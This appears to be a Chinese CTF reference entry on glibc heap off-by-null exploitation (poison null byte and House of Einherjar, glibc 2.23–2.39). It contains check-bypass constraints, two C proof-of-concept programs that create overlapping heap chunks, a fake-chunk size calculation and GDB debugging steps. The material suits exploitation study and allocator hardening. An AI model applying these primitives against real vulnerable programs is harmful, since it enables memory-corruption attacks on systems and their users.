---
id: glibc-off-by-null-poison-null-byte
title: "glibc off-by-null / poison null byte：2.23/2.27 与 2.29+ prev_size 检查绕过"
category: 02-Pwn
subcategory: heap
summary: "对比旧式 poison null byte 与 2.29+ 伪造 prev_size 的绕过路线。"
glibc_versions: [">=2.23", "<=2.39"]
arch: [amd64]
platform: [linux]
primitives: [off-by-null, oob-write, uaf]
provides: [chunk-overlap, tcache-poisoning]
mitigations_bypass: [unlink-checks, tcache-key, safe-linking]
reliability: medium
verified_on: []
tags: [glibc-2.23, glibc-2.27, glibc-2.29, glibc-2.35, glibc-2.39, off-by-null, poison-null-byte, house-of-einherjar, prev-size, prev-inuse, unlink, tcache, safe-linking]
sources:
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.23/poison_null_byte.c"
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.27/poison_null_byte.c"
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.35/poison_null_byte.c"
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.23/house_of_einherjar.c"
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.35/house_of_einherjar.c"
  - "D:/MyMarkdown/CTF-Resources/ctf-wiki/docs/zh/docs/pwn/linux/user-mode/heap/ptmalloc2/off-by-one.md"
  - "D:/MyMarkdown/CTF-Resources/ctf-wiki/docs/zh/docs/pwn/linux/user-mode/heap/ptmalloc2/unlink.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

| 版本 | 多出的检查/缓存 | off-by-null 的变化 |
|---|---|---|
| 2.23 | 无 tcache；无 `chunksize(P) != prev_size(next_chunk(P))` 的 unlink 检查 | 经典 Poison Null Byte：free(B) 后把 B.size 低字节 `0x11` 写成 0，使 0x211→0x200，再切分制造重叠；小尺寸即可 |
| 2.26 | `unlink` 增加 `chunksize(P) != prev_size(next_chunk(P))` 检查 | 缩小 B 后必须在 B 的新尾位置放入相同 size 假 footer，否则 unlink 报 `corrupted size vs. prev_size` |
| 2.27 | Ubuntu 默认启用 tcache；2.26 的 unlink 检查仍在 | 采用 >0x410 的尺寸（如 B 请求 0xa00，A/C 请求 0x500）绕过 tcache，仍可走旧 Poison Null Byte；小尺寸需填满 tcache 或关闭 |
| 2.29+ | 增加后向合并检查：`p = c - prev_size(c); chunksize(p) == prev_size(c)` 否则 `corrupted size vs. prev_size while consolidating` | 传统“缩小 size 忘记 b2”失效；需伪造一个 size 与 prev_size 完全相等的 fake chunk，并满足 unsorted/unlink 约束 |
| 2.32–2.33 | safe-linking 用于 tcache/fastbin；返回块对齐检查 | 重叠建立过程不变；后续 tcache poisoning 需要 heap leak + `target^(pos>>12)` |
| 2.34–2.39 | hooks 退出默认 API；本地 2.35/2.39 仍保留 `poison_null_byte` 与 `house_of_einherjar` PoC | 2.29+ 的 prev_size/fake chunk 约束继续；终点转向 FSOP/exit/TLS 等 |

**两种 off-by-null 目标字节**

| 模式 | 例子 | 效果 | 关键配套 |
|---|---|---|---|
| 缩小 size 模式 | B.size `0x211` → 低字节清 0 → `0x200` | 同时清 `PREV_INUSE` 并缩小 0x10；可把分配切到 B 内部 | 2.26+ 需在新尾写 `prev_size(next_chunk(B))=0x200` 假 footer |
| 只清 P 位模式 | C.size `0x101` → `0x100` | 不改变 chunksize，只让分配器认为前一块空闲 | 把前块末 8 字节设为 `prev_size`；fake chunk 的 size 必须等于它（House of Einherjar） |

**关键偏移与判据**

- `size(victim)` 在 `victim-0x8`；`prev_size(victim)` 在 `victim-0x10`。A 的最后一个可用字节溢出到下一 chunk 的 size 低字节；`malloc_usable_size(A)` 常等于 `chunksize(A)-8`，因此 `A[usable]` 正好命中下一块 size 的低字节。
- 后向合并检查（2.29 文本）：`if (!prev_inuse(p)) { prevsize=prev_size(p); size += prevsize; p = chunk_at_offset(p,-prevsize); if (chunksize(p)!=prevsize) ...; unlink_chunk(av,p); }`。代码里 p 起初是被 free 的 chunk（本文常称 victim），`p = chunk_at_offset(p,-prevsize)` 后 p 变成 fake chunk；检查比较的是 fake->size 与 prevsize。
- 2.29+ 绕过条件：`fake->size == victim->prev_size` 且 `fake->fd->bk == fake && fake->bk->fd == fake`。House of Einherjar 把 fake 放在可控堆块中并令 `fd=bk=fake`；2.35 `poison_null_byte.c` 则借 largebin 的 `fd_nextsize`/`bk_nextsize` 残值构造 fake 的 fd/bk，fake 在 `prev+0x10`、size 0x501，并在 `prev+0x500` 放 prev_size 0x500。
- tcache 前置限制：free 的 victim 若在 tcache 有槽，会先入 tcache，不会触发后向合并；需填满相应 tcache 档或让 victim 尺寸 >0x410。2.32+ 不需要给 safe-linking 改动这个合并步骤。

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

1. **溢出目标必须精确**：off-by-null 写的是下一 chunk 的 size 低字节，不是 `prev_size`。用 `malloc_usable_size(prev)` 算实际溢出偏移；误写到 prev_size 的低字节无法触发预期合并，或把 size 缩小成非法值。
2. **fake chunk 的 size 必须可证明地等于 prev_size**：2.29+ 的检查比 2.26 的 unlink size 检查更早触发。把 fake chunk 放在可控堆区，将其 size 字段设为 `victim - 0x10 - fake` 的距离；同时把 `prev_size(victim)` 写成同一个值。
3. **unlink 双向约束必须满足**：fake 必须是“看起来在某个双链表里”的块。常用自指：`fake->fd = fake; fake->bk = fake`，此时两个回链检查都通过。若 fake 的 size 落在 smallbin 范围仍只检查 fd/bk；落入 largebin 范围还需处理 nextsize 检查。
4. **地址依赖**：House of Einherjar 计算 fake_size 需要 fake 地址，远程必须有 heap leak；2.32+ 后续用 tcache 投毒时还要用泄漏地址编码 next。2.23/2.27 classic 路线也要精确知道 A 的 usable size 与 B 的布局。
5. **tcache 处理**：不能关闭远程 tcache，就填满与 victim 同尺寸的 7 个槽；经典 2.27 代码通过把 A/B/C 都选在 0x410 以上自然绕过 tcache。2.23 无 tcache，小尺寸即可。
6. **2.26 unlink 检查**：对“缩小 B”的经典法，在 B 缩小后的 `next_chunk(B)` 处（即 `B+new_size-0x10`）写 `new_size` 作为 footer，才能通过 `chunksize(P)==prev_size(next_chunk(P))`；这与 2.29+ 的 fake chunk size 校验是两项不同检查。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

```c
/* classic_poison_null_227.c: 2.23–2.27；尺寸都 >0x410 以避开 2.27 的 tcache。
   2.23 可删掉 footer 那一行；2.26+ 保留以通过 unlink 的 size-vs-prev_size 检查。 */
#include <assert.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
int main(void) {
    setbuf(stdout, NULL);
    uint8_t *a = malloc(0x500);                 /* chunk 0x510 */
    size_t real_a = malloc_usable_size(a);
    uint8_t *b = malloc(0xa00);                 /* chunk 0xa10，size 低字节 0x11 */
    uint8_t *c = malloc(0x500);                 /* chunk 0x510 */
    void *barrier = malloc(0x100); (void)barrier;
    *(size_t *)(b + 0x9f0) = 0xa00;             /* 2.26+：缩小后新尾处的 prev_size footer */
    free(b);                                    /* 0xa10 > 0x410，绕过 tcache 进 unsorted */
    a[real_a] = 0;                              /* B.size: 0xa11 -> 0xa00，清 P 位并缩小 */
    uint8_t *b1 = malloc(0x500);                /* 从缩小的 B 中切出 b1 */
    uint8_t *b2 = malloc(0x480);                /* b2 落在原 B 内，后续被重叠 */
    memset(b2, 'B', 0x480);
    free(b1); free(c);                          /* 触发 b1 与 c 的合并，遗漏 b2 */
    uint8_t *d = malloc(0xc00);                 /* 拿回覆盖 b2 的大块 */
    memset(d, 'D', 0xc00);
    assert(strstr((char *)b2, "DDDDDDDD") != NULL);
    puts("classic poison null ok (2.23/2.27)");
    return 0;
}
```

```c
/* einherjar_modern.c: 2.29–2.39，tcache 开启；fake chunk 放在 a 的用户区并自指 */
#include <assert.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <malloc.h>
int main(void) {
    setbuf(stdout, NULL);
    uintptr_t *a = malloc(0x38);                /* 实块 0x40；fake 基址用 a（用户区） */
    uint8_t *b = malloc(0x28);                  /* 实块 0x30 */
    uint8_t *c = malloc(0xf8);                  /* 实块 0x100，size=0x101 */
    size_t real_b = malloc_usable_size(b);
    b[real_b] = 0;                              /* 只清 C.size 的低字节 P 位：0x101 -> 0x100 */
    size_t fake_size = (size_t)((c - 2 * sizeof(size_t)) - (uint8_t *)a);
    a[0] = 0;                                   /* fake.prev_size */
    a[1] = fake_size;                           /* fake.size 必须等于 c.prev_size */
    a[2] = (uintptr_t)a;                        /* fake.fd = fake */
    a[3] = (uintptr_t)a;                        /* fake.bk = fake */
    *(size_t *)(&b[real_b - sizeof(size_t)]) = fake_size; /* 写 c.prev_size */
    uintptr_t *x[7];
    for (int i = 0; i < 7; i++) x[i] = malloc(0xf8);      /* 与 c 同档 0x100 */
    for (int i = 0; i < 7; i++) free(x[i]);               /* 填满 tcache，free(c) 才会合并 */
    free(c);                                    /* 后向合并 fake；2.29+ check 通过 */
    uint8_t *d = malloc(0x158);                 /* 合并块 0x160，从 a+0x10 返回 */
    assert((uint8_t *)d <= b && b < d + 0x160); /* d 覆盖 b */
    d[0x30] = 'Q';                              /* b 位于 d+0x30，验证重叠写 */
    assert(b[0] == 'Q');
    puts("modern House of Einherjar ok (2.29+)");
    return 0;
}
```

```python
# 远程改参：fake 地址已知后，fake_size 就是 c_prev_chunk_base - fake；注意 c 用户指针
fake = 0x5555555592a0
c_user = 0x555555559300
fake_size = (c_user - 0x10) - fake
assert fake_size % 0x10 == 0
print("prev_size(c) = fake->size =", hex(fake_size))
# 2.32+ 后续 tcache 投毒：stored = target ^ (victim >> 12)，pos 为 victim 用户区
```

```bash
# 定位是哪类检查失败；有调试符号时直接核对 fake/c 的 size
gdb -q ./einherjar_modern
(gdb) p/x *(size_t *)((char *)c - 8)
(gdb) p/x *(size_t *)((char *)c - 0x10)
(gdb) p/x *(size_t *)((char *)a + 8)
# 观察退出信息中的字符串：corrupted size vs. prev_size while consolidating
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

1. **溢出偏移算错**：用 `malloc(req)` 的 req 而不是 `malloc_usable_size(A)`，写到 B.prev_size 而不是 B.size。改用 `malloc_usable_size(prev)` 的返回值，并在 GDB 看 `size(victim)` 是否从 `0x101` 变为 `0x100`。
2. **2.26+ 缩块未放 fake footer**：分配/释放后报 `corrupted size vs. prev_size`（或 unsorted 检查）。按新 size 在 `next_chunk(B)` 写入同值 footer；2.29+ 还要把 fake chunk 的 size 也设成等于 prev_size。
3. **unlink 双向不一致**：报 `corrupted double-linked list`。让 `fake->fd`/`fake->bk` 自指，或把两端真实块分别改到回指 fake；largebin 路径注意 nextsize 检查。
4. **victim 被 tcache 接走**：free 后没有合并、后续 malloc 没有重叠。填满 victim 尺寸档（默认 7）或改选 >0x410 的尺寸；在 GDB 用 `heap bins` 确认 free 后进入 unsorted。
5. **后续 safe-linking 崩溃**：2.32+ 用重叠块写出的 tcache next 未编码、或用了错误地址作 pos。先在 fake 构造前获得 heap leak，再写 `target ^ (victim>>12)`；目标按 16 字节对齐并确认可写。
